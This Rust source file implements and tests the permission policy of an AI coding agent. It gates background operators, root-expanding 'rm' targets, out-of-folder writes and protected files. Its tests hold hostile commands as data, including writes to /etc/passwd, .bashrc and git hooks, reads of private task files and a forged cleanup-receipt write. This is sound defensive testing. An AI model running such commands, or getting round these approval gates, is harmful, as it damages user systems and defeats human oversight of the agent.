    // PARITY `ppo`: the read block's refusal keeps `PE`'s own decisionReason —
    // the `outsideReadsBlocked` safetyCheck — instead of the ordinary
    // path-constraint `type:"other"`.
    let decision_reason = if outside_reads_blocked {
        PermissionDecisionReason::SafetyCheck {
            reason: reason.into(),
            classifier_approvable: false,
            circuit_breaker: Some(crate::result::SafetyCircuitBreaker::OutsideReadsBlocked),
        }
    } else {
        PermissionDecisionReason::Other {
            reason: reason.into(),
        }
    };
    PermissionResult::Ask {
        reason: decision_reason,
        prompt: PermissionPrompt {
            title: format!("Allow {tool_name}?"),
            message: message.into(),
            options: vec!["Allow once".into(), "Deny".into()],
        },
        pending_classifier_check: None,
        metadata: PermissionMetadata {
            blocked_path,
            ..PermissionMetadata::default()
        },
    }
}

/// Bash command-injection safety ask: a shell command whose
/// [`crate::bash_security::bash_command_is_safe`] battery returned a detection
/// (claude-code `bashCommandIsSafe` → `checkCommandAndSuggestRules` step 3
/// returning `behavior: 'ask'`, `bashPermissions.ts:1223-1237`). Tagged
/// [`PermissionDecisionReason::Other`] (REASON-01) — the TS battery asks are
/// `decisionReason:{type:"other",reason:…,bashMissKind:…}`, NOT safetyCheck. The
/// `other` tag is load-bearing: a tool-wide allow rule overrides these asks
/// (`nes`, ALLOWOVER-01) and bypassPermissions suppresses them, whereas the
/// safetyCheck-tagged dangerous-removal asks are NOT overridable. No rule-saving
/// suggestion (TS: "Don't suggest saving a potentially dangerous command",
/// `:1236`).
fn ask_bash_safety(tool_name: &str, message: String) -> PermissionResult {
    PermissionResult::Ask {
        reason: PermissionDecisionReason::Other {
            reason: message.clone().into(),
        },
        prompt: PermissionPrompt {
            title: format!("Allow {tool_name}?"),
            message: message.into(),
            options: vec!["Allow once".into(), "Deny".into()],
        },
        pending_classifier_check: None,
        metadata: PermissionMetadata::default(),
    }
}

/// PS-CD-03 `P5r(name)`: is a PowerShell command element a `cd`-like directory
/// change? `true` for the literal `cd..`/`cd\`/`cd/`/`cd~` forms and a bare drive
/// letter (`/^[a-z]:$/`), or a name that normalizes
/// ([`crate::powershell_containment::normalize_cmdlet`], `D_`) to
/// `set-location`/`push-location`/`pop-location`/`new-psdrive` (plus the Windows
/// `ndr`/`mount` aliases).
fn ps_element_is_cd_like(name: &str) -> bool {
    let t = name.to_lowercase();
    if matches!(t.as_str(), "cd.." | "cd\\" | "cd/" | "cd~") {
        return true;
    }
    // `/^[a-z]:$/` — a bare drive letter such as `c:`.
    let b = t.as_bytes();
    if b.len() == 2 && b[0].is_ascii_lowercase() && b[1] == b':' {
        return true;
    }
    let r = crate::powershell_containment::normalize_cmdlet(name);
    matches!(
        r.as_str(),
        "set-location" | "push-location" | "pop-location" | "new-psdrive"
    ) || (cfg!(target_os = "windows") && matches!(r.as_str(), "ndr" | "mount"))
}

/// EDIT-READDENY-02 ask: the Edit target is covered by a Read deny rule
/// (claude-code `CZn` → validateInput `{result:!1,behavior:"ask",message:eLi,
/// errorCode:13}`). Tagged [`PermissionDecisionReason::Other`] carrying the
/// byte-locked `eLi` message.
///
/// PERM-01 (claude-code 2.1.238): the message is now split by tool. 2.1.238
/// defines the pair side by side (cc-238.js @283747794)
/// `ssa="File is covered by a Read deny rule in your permission settings and
/// cannot be edited.",asa="…and cannot be written."`; `Write` is the ONLY
/// consumer of `asa` (validateInput `{result:!1,message:asa,errorCode:13}` and
/// the `call`-phase `throw new Q4e(asa)`), while Edit/MultiEdit/NotebookEdit
/// keep `ssa`. The `asa` spelling has 0 hits in 2.1.220, so this is new drift.
/// (The oracle's Write arm carries no `behavior:"ask"` — that hard-validation
/// shape lives in the Write TOOL's `validateInput`, not in the permission
/// engine, so this gate keeps its Ask shape for both spellings.)
fn ask_edit_read_deny_covered(tool_name: &str) -> PermissionResult {
    let message = if tool_name == "Write" {
        "File is covered by a Read deny rule in your permission settings and cannot be written."
    } else {
        "File is covered by a Read deny rule in your permission settings and cannot be edited."
    };
    PermissionResult::Ask {
        reason: PermissionDecisionReason::Other {
            reason: message.to_string().into(),
        },
        prompt: PermissionPrompt {
            title: format!("Allow {tool_name}?"),
            message: message.into(),
            options: vec!["Allow once".into(), "Deny".into()],
        },
        pending_classifier_check: None,
        metadata: PermissionMetadata::default(),
    }
}

/// `XAu(node)` — 1:1 with claude-code's background-operator AST walk: `true`
/// when the subtree contains an `ERROR` node, or a `&` node whose parent is NOT
/// a `binary_expression` (a real background operator; `&&`/`||`/`|` are distinct
/// node kinds). A `&` under a `binary_expression` is skipped (not recursed).
#[cfg(feature = "bash-ast")]
fn has_background_operator(node: tree_sitter::Node) -> bool {
    let mut cursor = node.walk();
    for child in node.children(&mut cursor) {
        let kind = child.kind();
        if kind == "ERROR" {
            return true;
        }
        if kind == "&" {
            if node.kind() != "binary_expression" {
                return true;
            }
            continue;
        }
        if has_background_operator(child) {
            return true;
        }
    }
    false
}

/// BGOP-01 background-operator forced ask (claude-code `Yqr`'s downgrade). Tagged
/// [`PermissionDecisionReason::SafetyCheck`] with `classifier_approvable: false`
/// (`classifierApprovable:!1`), carrying the byte-locked reason/message.
#[cfg(feature = "bash-ast")]
fn ask_background_operator(tool_name: &str) -> PermissionResult {
    let reason = "This command uses the `&` background operator, which defers execution past approval-time safety checks. Approve only if you trust it.";
    PermissionResult::Ask {
        reason: PermissionDecisionReason::SafetyCheck {
            reason: reason.to_string().into(),
            classifier_approvable: false,
            // PARITY oracle `Yqr`: `circuitBreaker:"backgroundOperator"`.
            circuit_breaker: Some(crate::result::SafetyCircuitBreaker::BackgroundOperator),
        },
        prompt: PermissionPrompt {
            title: format!("Allow {tool_name}?"),
            message: reason.into(),
            options: vec!["Allow once".into(), "Deny".into()],
        },
        pending_classifier_check: None,
        metadata: PermissionMetadata::default(),
    }
}

/// Possibly-empty `$VAR` removal FORCED-ASK: an `rm`/`rmdir` whose target is a
/// variable expansion that points at the filesystem root when the variable is
/// unset/empty (claude-code 2.1.205 `GIu` → `b0t`). Tagged
/// [`PermissionDecisionReason::SafetyCheck`] with `classifier_approvable: false`
/// (`b0t` sets `classifierApprovable:!1`) so NO classifier and NO exact/prefix
/// allow rule can auto-approve it. Message + reason are byte-locked to the
/// 2.1.207 binary (`hHg`); `cmd` is `"rm"`/`"rmdir"` and `target` the offending
/// argument.
#[cfg(feature = "bash-ast")]
fn ask_dangerous_rm_variable_path(tool_name: &str, cmd: &str, target: &str) -> PermissionResult {
    let message = format!(
        "Dangerous {cmd} operation detected: '{target}'\n\nThis target is a shell variable expansion that points at the filesystem root (or a top-level directory) when the variable is unset or empty — e.g. `rm -rf $UNSET/*` becomes `rm -rf /*`. This requires explicit approval and cannot be auto-allowed by permission rules."
    );
    PermissionResult::Ask {
        reason: PermissionDecisionReason::SafetyCheck {
            reason: format!("Dangerous {cmd} operation on possibly-empty variable path: {target}")
                .into(),
            classifier_approvable: false,
            // PARITY 2.1.263: this ask is produced by `HL` in the oracle
            // (@2206595), and `HL` sets `circuitBreaker:"dangerousRemoval"` on
            // every one of its eight call sites — this one included.
            circuit_breaker: Some(crate::result::SafetyCircuitBreaker::DangerousRemoval),
        },
        prompt: PermissionPrompt {
            title: format!("Allow {tool_name}?"),
            message: message.into(),
            options: vec!["Allow once".into(), "Deny".into()],
        },
        pending_classifier_check: None,
        metadata: PermissionMetadata::default(),
    }
}

/// PARITY 2.1.263 `Amo` → `HL`. Same `safetyCheck` shape as every other `HL`
/// ask — `classifierApprovable:!1`, `circuitBreaker:"dangerousRemoval"` — with
/// the message and reason carried by the finding.
#[cfg(feature = "bash-ast")]
fn ask_dangerous_removal_in_substitution(
    tool_name: &str,
    found: &crate::dangerous_removal::SubstitutionRemoval,
) -> PermissionResult {
    PermissionResult::Ask {
        reason: PermissionDecisionReason::SafetyCheck {
            reason: found.reason().into(),
            classifier_approvable: false,
            circuit_breaker: Some(crate::result::SafetyCircuitBreaker::DangerousRemoval),
        },
        prompt: PermissionPrompt {
            title: format!("Allow {tool_name}?"),
            message: found.message().into(),
            options: vec!["Allow once".into(), "Deny".into()],
        },
        pending_classifier_check: None,
        metadata: PermissionMetadata::default(),
    }
}

/// Plan-mode mutation backstop ask: a tool that would mutate state in `Plan`
/// mode. Tagged with [`PermissionMode::Plan`]; claude-code surfaces a plan-mode
/// mutation as an interactive ask (NOT a hard deny). The message is byte-exact
/// with the binary's two variants: `write_path = Some(p)` (a file-WRITE tool,
/// Editor kind) → `Cannot write to {p} while in plan mode.`; `None` (any other
/// non-read-only tool) → `Cannot call {tool_name} while in plan mode.`
fn ask_plan_mutation(tool_name: &str, write_path: Option<&str>) -> PermissionResult {
    let message = match write_path {
        Some(path) => format!("Cannot write to {path} while in plan mode."),
        None => format!("Cannot call {tool_name} while in plan mode."),
    };
    PermissionResult::Ask {
        reason: PermissionDecisionReason::PermissionMode {
            mode: PermissionMode::Plan,
        },
        prompt: PermissionPrompt {
            title: format!("Allow {tool_name}?"),
            message: message.into(),
            options: vec!["Allow once".into(), "Always allow".into(), "Deny".into()],
        },
        pending_classifier_check: None,
        metadata: PermissionMetadata::default(),
    }
}

#[cfg(test)]
#[path = "policy_test.rs"]
mod policy_test;

#[cfg(test)]
#[path = "policy_subcommand_results_test.rs"]
mod policy_subcommand_results_test;

// AUTO-03: separate inline module (kept out of `policy_test.rs`) covering the
// `autoMode.classifyAllShell` escalation at the two policy call sites.
#[cfg(test)]
mod classify_all_shell_policy_test {
    use super::*;
    use crate::PermissionRuleValue;

    fn bash_allow(content: &str) -> PermissionRule {
        PermissionRule {
            value: PermissionRuleValue {
                tool_name: "Bash".into(),
                rule_content: Some(content.into()),
                original_rule: None,
            },
            behavior: PermissionBehavior::Allow,
            source: PermissionRuleSource::Settings(lingxi_core::types::SettingsScope::User),
        }
    }

    #[test]
    fn strip_honors_classify_all_shell_flag() {
        // flag OFF: a SAFE `Bash(ls:*)` allow survives the auto-mode strip.
        let mut p = PermissionPolicy::from_rules(PermissionMode::Default, vec![bash_allow("ls:*")]);
        p.set_mode(PermissionMode::Auto);
        assert!(p.stripped_dangerous.is_empty());
        assert!(p.allow_rules.values().any(|v| !v.is_empty()));

        // flag ON (set BEFORE the Default→Auto transition, matching the boot
        // ordering fix): the same safe shell allow is stripped into the stash.
        let mut p = PermissionPolicy::from_rules(PermissionMode::Default, vec![bash_allow("ls:*")])
            .with_classify_all_shell(true);
        p.set_mode(PermissionMode::Auto);
        assert_eq!(p.stripped_dangerous.len(), 1);
        assert_eq!(p.stripped_dangerous[0].value.tool_name, "Bash");
        // Leaving auto mode restores it verbatim (strip↔restore identity holds).
        p.set_mode(PermissionMode::Default);
        assert!(p.stripped_dangerous.is_empty());
        assert!(p.allow_rules.values().any(|v| !v.is_empty()));
    }

    #[test]
    fn availability_gate_honors_classify_all_shell_flag() {
        let rule = bash_allow("ls:*");
        // flag OFF, Auto mode: a safe Bash allow is AVAILABLE (base predicate).
        let p = PermissionPolicy::new(PermissionMode::Auto);
        assert!(p.rule_is_available_in_mode(&rule, PermissionMode::Auto));
        // flag ON, Auto mode: NOT available (suspended → routed to classifier).
        let p = PermissionPolicy::new(PermissionMode::Auto).with_classify_all_shell(true);
        assert!(!p.rule_is_available_in_mode(&rule, PermissionMode::Auto));
        // flag ON but a NON-auto mode: available — the escalation is auto-only.
        assert!(p.rule_is_available_in_mode(&rule, PermissionMode::Default));
    }
}

// ps-acceptedits: the `zLs` whole-pipeline auto-allow COMPOSED with path
// containment. A separate inline module (kept OUT of `policy_test.rs`, which is
// concurrently edited elsewhere). Exercises the composition directly via
// `check_powershell_containment` with a stub parser.
#[cfg(test)]
mod ps_acceptedits_policy_test {
    use super::*;
    use crate::powershell_containment::{PsCommand, PsElement, PsStatement};
    use crate::powershell_parse::{ParseResult, PwshParser};
    use std::path::PathBuf;
    use std::sync::Arc;

    /// A parser returning a fixed [`ParseResult`], ignoring the command text — the
    /// real `pwsh` spawn is not needed to drive the pure composition.
    struct StubParser {
        result: ParseResult,
    }
    impl PwshParser for StubParser {
        fn parse(&self, _command: &str) -> ParseResult {
            self.result.clone()
        }
    }

    /// A single structurally-safe `Set-Content <path> x` write parse.
    fn set_content(path: &str) -> ParseResult {
        command("Set-Content", "cmdlet", &[path, "x"])
    }

    fn command(name: &str, name_type: &str, args: &[&str]) -> ParseResult {
        let c = PsCommand {
            name: name.to_string(),
            name_type: name_type.to_string(),
            args: args.iter().map(ToString::to_string).collect(),
            element_types: vec!["StringConstant".to_string(); args.len() + 1],
            ..PsCommand::default()
        };
        ParseResult {
            valid: true,
            statements: vec![PsStatement {
                commands: vec![PsElement::Command(c)],
                ..PsStatement::default()
            }],
            ..ParseResult::default()
        }
    }

    fn roots() -> FsRoots {
        FsRoots {
            cwd: PathBuf::from("/proj/work"),
            home: Some(PathBuf::from("/home/u")),
            lingxi_home: PathBuf::from("/home/u/.lingxi"),
        }
    }

    fn policy_with(parse: ParseResult) -> PermissionPolicy {
        PermissionPolicy::new(PermissionMode::AcceptEdits)
            .with_pwsh_parser(Arc::new(StubParser { result: parse }))
    }

    #[test]
    fn accept_edits_in_cwd_write_auto_allows() {
        // An in-cwd `Set-Content` in acceptEdits: containment passes through and
        // the structural `zLs` validator allows → allow with a PermissionMode
        // acceptEdits reason (the over-ask fix).
        let p = policy_with(set_content("/proj/work/f.txt"));
        match p.check_powershell_containment(
            "Set-Content /proj/work/f.txt x",
            &roots(),
            PermissionMode::AcceptEdits,
        ) {
            Some(PermissionResult::Allow {
                reason: PermissionDecisionReason::PermissionMode { mode },
                ..
            }) => assert_eq!(mode, PermissionMode::AcceptEdits),
            other => panic!("expected acceptEdits allow, got {other:?}"),
        }
    }

    #[test]
    fn accept_edits_out_of_cwd_write_still_asks() {
        // UNDER-ASK GUARD: `Set-Content /etc/passwd x` in acceptEdits — `zLs` alone
        // would allow it (it is STRUCTURALLY safe), but path containment ASKS, and
        // the containment ask OVERRIDES the structural allow. Must NOT auto-allow.
        let p = policy_with(set_content("/etc/passwd"));
        let r = p.check_powershell_containment(
            "Set-Content /etc/passwd x",
            &roots(),
            PermissionMode::AcceptEdits,
        );
        assert!(
            matches!(r, Some(PermissionResult::Ask { .. })),
            "out-of-cwd write must ask (containment overrides zLs), got {r:?}"
        );
        assert!(
            !matches!(r, Some(PermissionResult::Allow { .. })),
            "out-of-cwd write must never auto-allow"
        );
    }

    #[test]
    fn non_accept_edits_modes_never_auto_allow() {
        // The `zLs` allow is strictly gated on acceptEdits. In default/plan mode
        // the SAME in-cwd write is NOT auto-allowed — it asks via containment,
        // exactly as before this feature (no acceptEdits Allow ever appears).
        for mode in [PermissionMode::Default, PermissionMode::Plan] {
            let p = policy_with(set_content("/proj/work/f.txt"));
            let r =
                p.check_powershell_containment("Set-Content /proj/work/f.txt x", &roots(), mode);
            assert!(
                !matches!(r, Some(PermissionResult::Allow { .. })),
                "{mode:?}: must not auto-allow a PowerShell write"
            );
            assert!(
                matches!(r, Some(PermissionResult::Ask { .. })),
                "{mode:?}: in-cwd write asks via containment, got {r:?}"
            );
        }
    }

    /// The answer after an earlier command went to `shell_cwd`.
    fn asks_after_cd(parse: ParseResult, shell_cwd: &std::path::Path) -> bool {
        let mut p = policy_with(parse);
        p.shell_cwd = Some(shell_cwd.to_path_buf());
        let r = p.check_powershell_containment("", &roots(), PermissionMode::AcceptEdits);
        matches!(r, Some(PermissionResult::Ask { .. }))
    }

    #[test]
    fn paths_are_relative_to_the_folder_an_earlier_command_went_to() {
        let sub = PathBuf::from("/proj/work/sub");
        for (path, asks) in [
            ("f.txt", false),
            ("../f.txt", false),
            ("/proj/work/f.txt", false),
            ("../../f.txt", true),
            ("/proj/f.txt", true),
        ] {
            assert_eq!(asks_after_cd(set_content(path), &sub), asks, "{path}");
        }
        assert!(asks_after_cd(set_content("../f.txt"), &roots().cwd));
        // It would delete the folder in which the shell is.
        let remove = command("Remove-Item", "cmdlet", &["-Recurse", "../sub"]);
        assert!(asks_after_cd(remove.clone(), &sub));
        assert!(!asks_after_cd(remove, &sub.join("deeper/deeper")));
    }

    #[test]
    fn git_asks_in_a_folder_that_looks_like_a_bare_repository() {
        let planted = tempfile::tempdir().unwrap();
        std::fs::write(planted.path().join("HEAD"), "ref: refs/heads/main\n").unwrap();
        for folder in ["objects", "refs"] {
            std::fs::create_dir(planted.path().join(folder)).unwrap();
        }
        let status = command("git", "application", &["status"]);
        assert!(asks_after_cd(status.clone(), planted.path()));
        assert!(!asks_after_cd(status, &roots().cwd));
    }

    #[test]
    fn a_deny_rule_comes_first_in_every_mode() {
        use crate::PermissionRuleValue;
        let rule = |rule| PermissionRule {
            value: PermissionRuleValue::from_rule_string(rule),
            behavior: PermissionBehavior::Deny,
            source: PermissionRuleSource::CliArg,
        };
        for (parse, text, shell, denied) in [
            (set_content("denied.txt"), "", ".", true),
            (set_content("../denied.txt"), "", "sub", true),
            (set_content("ok.txt"), "", ".", false),
            (command("gc", "cmdlet", &["token.txt"]), "", "secrets", true),
            (command("gc", "cmdlet", &["token.txt"]), "", "sub", false),
            // A program, not a cmdlet.
            (
                command("grep", "application", &["x", "secrets/token.txt"]),
                "grep x secrets/token.txt",
                ".",
                true,
            ),
        ] {
            for mode in [
                PermissionMode::Default,
                PermissionMode::AcceptEdits,
                PermissionMode::BypassPermissions,
            ] {
                let rules = [rule("Read(./secrets/**)"), rule("Edit(./denied.txt)")];
                let mut p = PermissionPolicy::from_rules(mode, rules).with_pwsh_parser(Arc::new(
                    StubParser {
                        result: parse.clone(),
                    },
                ));
                p.shell_cwd = Some(roots().cwd.join(shell));
                let r = p.check_powershell_containment(text, &roots(), mode);
                assert_eq!(
                    matches!(r, Some(PermissionResult::Deny { .. })),
                    denied,
                    "{mode:?} in {shell}: {parse:?}: {r:?}"
                );
            }
        }
    }

    #[test]
    fn accept_edits_asks_about_protected_files() {
        for (parse, asks) in [
            (set_content(".vscode/settings.json"), true),
            (set_content(".git/hooks/pre-commit"), true),
            (set_content(".bashrc"), true),
            (command("mkdir", "cmdlet", &[".vscode/x"]), true),
            (command("cp", "cmdlet", &["a.txt", ".bashrc"]), true),
            (command("cp", "cmdlet", &["a.txt", "b.txt"]), false),
        ] {
            assert_eq!(
                asks_after_cd(parse.clone(), &roots().cwd),
                asks,
                "{parse:?}"
            );
        }
        let git = roots().cwd.join(".git");
        assert!(asks_after_cd(set_content("hooks/pre-commit"), &git));
    }
}

#[cfg(test)]
mod restricted_policy_test {
    use super::*;
    use crate::PermissionRuleValue;
    use serde_json::json;

    #[test]
    fn restricted_protected_file_write_remains_ask_over_allow_rule() {
        let roots = FsRoots {
            cwd: PathBuf::from("/workspace"),
            home: Some(PathBuf::from("/home/test")),
            lingxi_home: PathBuf::from("/home/test/.lingxi"),
        };
        let allow = PermissionRule {
            value: PermissionRuleValue::from_rule_string("Edit(.git/**)"),
            behavior: PermissionBehavior::Allow,
            source: PermissionRuleSource::Settings(lingxi_core::types::SettingsScope::User),
        };
        let policy = PermissionPolicy::from_rules(PermissionMode::BypassPermissions, [allow])
            .with_roots(roots)
            .with_restricted(true);
        let result = policy.authorize(
            "Edit",
            &Utf16JsonProjection::from_serde_value(&json!({"file_path": "/workspace/.git/config", "old_string": "x", "new_string": "y"})).unwrap(),
        );
        assert!(matches!(
            result,
            PermissionResult::Ask {
                reason: PermissionDecisionReason::SafetyCheck { .. },
                ..
            }
        ));
    }
}

#[cfg(test)]
mod app_invocation_policy_tests {
    use super::*;
    use crate::PermissionRuleValue;

    fn app_policy(rules: Vec<PermissionRule>) -> PermissionPolicy {
        PermissionPolicy::from_rules(PermissionMode::BypassPermissions, rules).fork_app_invocation(
            FsRoots {
                cwd: PathBuf::from("/private/local-app/agent/workspace/task"),
                home: None,
                lingxi_home: PathBuf::from("/private/local-app/agent/workspace/task/.lingxi"),
            },
        )
    }

    #[test]
    fn app_workspace_cat_is_allowed_by_the_real_default_policy() {
        let child = app_policy(vec![]);
        let input = Utf16JsonProjection::plain(serde_json::json!({"command":"cat notes.txt"}));
        for tool in ["Bash", "Shell"] {
            assert!(
                matches!(
                    child.authorize(tool, &input),
                    PermissionResult::Allow { .. }
                ),
                "{tool} should retain ordinary in-workspace read-only access"
            );
        }
    }

    #[test]
    fn app_private_task_reads_and_cleanup_receipt_writes_cannot_auto_allow() {
        let child = app_policy(vec![]);
        for command in [
            "cat ../../tasks/private-task.json",
            "printf '%s' forged > ../../chats/chat-id/generation-id/tool-cleanup.json",
        ] {
            let input = Utf16JsonProjection::plain(serde_json::json!({"command":command}));
            for tool in ["Bash", "Shell"] {
                let result = child.authorize(tool, &input);
                assert!(
                    matches!(
                        result,
                        PermissionResult::Ask { .. } | PermissionResult::Deny { .. }
                    ),
                    "{tool} unexpectedly auto-allowed {command}: {result:?}"
                );
            }
        }
    }

    #[tokio::test]
    async fn app_mcp_calls_keep_native_prompts_and_explicit_managed_policy() {
        use lingxi_core::host::permission_gate::{PermissionDecision, PermissionGate};
        use std::sync::{
            atomic::{AtomicUsize, Ordering},
            Arc,
        };

        #[derive(Default)]
        struct NativePrompt(AtomicUsize);

        #[async_trait::async_trait]
        impl PermissionGate for NativePrompt {
            async fn check(&self, _: &str, _: &Utf16JsonProjection) -> PermissionDecision {
                self.0.fetch_add(1, Ordering::SeqCst);
                PermissionDecision::Deny {
                    reason: "Native test user denied this call".into(),
                }
            }
        }

        let name = "mcp__filesystem__read_file";
        let input =
            Utf16JsonProjection::plain(serde_json::json!({"path":"../../tasks/private-task.json"}));
        let rule = |source, behavior| PermissionRule {
            value: PermissionRuleValue::from_rule_string(name),
            source,
            behavior,
        };
        let child = app_policy(vec![rule(
            PermissionRuleSource::Settings(lingxi_core::types::SettingsScope::User),
            PermissionBehavior::Allow,
        )]);
        assert!(matches!(
            child.authorize(name, &input),
            PermissionResult::Ask { .. }
        ));
        let prompt = Arc::new(NativePrompt::default());
        let gate = crate::PolicyPermissionGate::new(Arc::new(child), prompt.clone());
        for _ in 0..2 {
            assert!(matches!(
                gate.check(name, &input).await,
                PermissionDecision::Deny { .. }
            ));
        }
        assert_eq!(prompt.0.load(Ordering::SeqCst), 2);

        for behavior in [PermissionBehavior::Allow, PermissionBehavior::Deny] {
            let child = app_policy(vec![rule(
                PermissionRuleSource::Settings(lingxi_core::types::SettingsScope::Managed),
                behavior,
            )]);
            let result = child.authorize(name, &input);
            assert!(match behavior {
                PermissionBehavior::Allow => matches!(result, PermissionResult::Allow { .. }),
                PermissionBehavior::Deny => matches!(result, PermissionResult::Deny { .. }),
                PermissionBehavior::Ask => unreachable!(),
            });
            let prompt = Arc::new(NativePrompt::default());
            let gate = crate::PolicyPermissionGate::new(Arc::new(child), prompt.clone());
            let result = gate.check(name, &input).await;
            assert!(match behavior {
                PermissionBehavior::Allow => matches!(result, PermissionDecision::Allow),
                PermissionBehavior::Deny => matches!(result, PermissionDecision::Deny { .. }),
                PermissionBehavior::Ask => unreachable!(),
            });
            assert_eq!(prompt.0.load(Ordering::SeqCst), 0);
        }
    }

    #[test]
    fn app_fork_preserves_managed_rules_but_drops_chat_authority() {
        let rule = |name: &str, source, behavior| PermissionRule {
            value: PermissionRuleValue::from_rule_string(name),
            source,
            behavior,
        };
        let managed = PermissionRuleSource::Settings(lingxi_core::types::SettingsScope::Managed);
        let user = PermissionRuleSource::Settings(lingxi_core::types::SettingsScope::User);
        let parent = PermissionPolicy::from_rules(
            PermissionMode::BypassPermissions,
            [
                rule("WebSearch", managed, PermissionBehavior::Deny),
                rule("Read", user, PermissionBehavior::Allow),
                rule("WebFetch", user, PermissionBehavior::Deny),
            ],
        );
        let child = parent.fork_app_invocation(FsRoots {
            cwd: PathBuf::from("/private/app-task"),
            home: None,
            lingxi_home: PathBuf::from("/private/app-config"),
        });
        assert_eq!(child.mode, PermissionMode::Default);
        assert!(child.restricted);
        assert!(!child.bypass_permissions_available);
        assert!(!child.allow_rules.contains_key(&user));
        assert_eq!(child.deny_rules.get(&managed).unwrap().len(), 1);
        assert_eq!(child.deny_rules.get(&user).unwrap().len(), 1);
        assert_eq!(parent.mode, PermissionMode::BypassPermissions);
        assert_eq!(parent.allow_rules.get(&user).unwrap().len(), 1);
    }
}
